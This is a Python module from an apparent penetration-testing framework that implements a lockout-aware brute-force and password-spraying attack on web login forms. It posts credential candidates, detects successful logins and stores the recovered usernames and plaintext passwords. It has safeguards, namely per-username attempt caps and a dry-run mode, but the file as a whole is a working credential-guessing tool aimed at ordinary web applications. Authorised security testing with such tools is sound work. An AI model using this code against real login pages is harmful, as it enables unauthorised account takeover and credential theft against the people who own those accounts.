"""web.access.login-bruteforce — lockout-aware login brute force / spraying.

Mirrors: hydra / Medusa / Burp Intruder. STATE_CHANGING: each attempt posts
credentials to the target login form, so the module respects the engagement
lockout guard by capping attempts per username and stops trying more
passwords for a username once a login succeeds.
"""
from __future__ import annotations

from typing import Any, Optional

from froot.core.module import Finding, Impact, Module, ModuleContext, ModuleResult, Phase
from froot.core.registry import default_registry
from froot.domains.web.model.login import (
    attempt_limit,
    is_login_success,
    parse_candidates,
)
from froot.domains.web.proto.http_client import HttpClient, HttpError
from froot.store.credentials import Credential, CredKind


def _dedupe(values: list[str]) -> list[str]:
    seen: set[str] = set()
    result: list[str] = []
    for value in values:
        if value not in seen:
            seen.add(value)
            result.append(value)
    return result


class LoginBruteforceModule(Module):
    id = "web.access.login-bruteforce"
    phase = Phase.ACCESS
    impact = Impact.STATE_CHANGING
    attack_ids = ("T1110.003",)
    summary = "Try credential candidates against a web login form with lockout-aware caps"
    mirrors = "hydra / Medusa / Burp Intruder"
    options = (
        (
            ("--login-path",),
            {
                "default": "/login",
                "show_default": True,
                "help": "path of the login form endpoint",
            },
        ),
        (
            ("--username-field",),
            {
                "default": "username",
                "show_default": True,
                "help": "form field name for the username",
            },
        ),
        (
            ("--password-field",),
            {
                "default": "password",
                "show_default": True,
                "help": "form field name for the password",
            },
        ),
        (
            ("--usernames",),
            {
                "default": None,
                "help": "comma-separated usernames (defaults to the supplied auth username)",
            },
        ),
        (
            ("--passwords",),
            {
                "default": None,
                "help": "comma-separated passwords (defaults to the supplied auth password)",
            },
        ),
        (
            ("--failure-marker",),
            {
                "default": None,
                "help": "response text that marks a failed login (overrides status heuristics)",
            },
        ),
        (
            ("--lockout-threshold",),
            {
                "default": 5,
                "type": int,
                "show_default": True,
                "help": "account lockout threshold used to compute the per-username cap",
            },
        ),
    )

    def _login_path(self, ctx: ModuleContext) -> str:
        params = ctx.params or {}
        return params.get("login_path") or "/login"

    def _threshold(self, ctx: ModuleContext) -> int:
        params = ctx.params or {}
        threshold = params.get("lockout_threshold")
        return 5 if threshold is None else int(threshold)

    def _usernames(self, ctx: ModuleContext) -> list[str]:
        params = ctx.params or {}
        usernames = _dedupe(parse_candidates(params.get("usernames")))
        if not usernames and getattr(ctx.auth, "username", None):
            usernames = [ctx.auth.username]
        return usernames

    def _passwords(self, ctx: ModuleContext) -> list[str]:
        params = ctx.params or {}
        passwords = _dedupe(parse_candidates(params.get("passwords")))
        if not passwords and getattr(ctx.auth, "password", None):
            passwords = [ctx.auth.password]
        return passwords

    def _planned_attempts(
        self, ctx: ModuleContext
    ) -> list[tuple[str, str, str]]:
        path = self._login_path(ctx)
        usernames = self._usernames(ctx)
        passwords = self._passwords(ctx)
        limit = attempt_limit(ctx, threshold=self._threshold(ctx))

        planned: list[tuple[str, str, str]] = []
        seen: set[tuple[str, str, str]] = set()
        for username in usernames:
            used = 0
            for password in passwords:
                if limit is not None and used >= limit:
                    break
                entry = (username, password, path)
                if entry in seen:
                    continue
                seen.add(entry)
                planned.append(entry)
                used += 1
        return planned

    def run(self, ctx: ModuleContext) -> ModuleResult:
        params = ctx.params or {}
        username_field = params.get("username_field") or "username"
        password_field = params.get("password_field") or "password"
        failure_marker = params.get("failure_marker") or None

        attempts = self._planned_attempts(ctx)
        findings: list[Finding] = []
        succeeded: set[str] = set()
        attempted = 0

        client = HttpClient(ctx.auth).connect()
        try:
            for username, password, path in attempts:
                if username in succeeded:
                    continue
                try:
                    resp = client.request(
                        "POST",
                        path,
                        data={
                            username_field: username,
                            password_field: password,
                        },
                        follow_redirects=False,
                    )
                except HttpError:
                    continue
                attempted += 1
                if not is_login_success(resp, failure_marker=failure_marker):
                    continue

                succeeded.add(username)
                findings.append(
                    Finding(
                        summary=(
                            f"valid login for '{username}' at {path} "
                            f"({resp.status_code})"
                        ),
                        severity="high",
                        data={
                            "username": username,
                            "password": password,
                            "status_code": resp.status_code,
                        },
                    )
                )
                if ctx.store is not None:
                    base_url = getattr(ctx.auth, "base_url", "") or ""
                    ctx.store.add_credential(
                        Credential(
                            principal=username,
                            domain=base_url,
                            kind=CredKind.PASSWORD,
                            secret=password,
                            source_module=self.id,
                        )
                    )
        finally:
            client.close()

        return ModuleResult(
            findings=findings,
            raw={
                "attempted": attempted,
                "successes": len(findings),
                "succeeded_usernames": sorted(succeeded),
            },
        )

    def dry_run(self, ctx: ModuleContext) -> ModuleResult:
        attempts = self._planned_attempts(ctx)
        paths = sorted({path for _, _, path in attempts}) or [self._login_path(ctx)]
        username_count = len(self._usernames(ctx))
        limit: Optional[int] = attempt_limit(ctx, threshold=self._threshold(ctx))

        if username_count == 0 or not attempts:
            summary = (
                f"would attempt no logins at {', '.join(paths)}: no usernames or "
                "passwords supplied (no requests were sent)"
            )
        else:
            cap_text = "unlimited" if limit is None else str(limit)
            summary = (
                f"would try {len(attempts)} login attempt(s) across "
                f"{username_count} username(s) at {', '.join(paths)} "
                f"(cap per username: {cap_text}; no requests were sent)"
            )

        data: dict[str, Any] = {
            "paths": paths,
            "username_count": username_count,
            "attempt_count": len(attempts),
            "cap": limit,
            "requests_sent": 0,
        }
        return ModuleResult(
            findings=[Finding(summary=summary, severity="info", data=dict(data))],
            raw=dict(data),
        )


default_registry.register(LoginBruteforceModule())
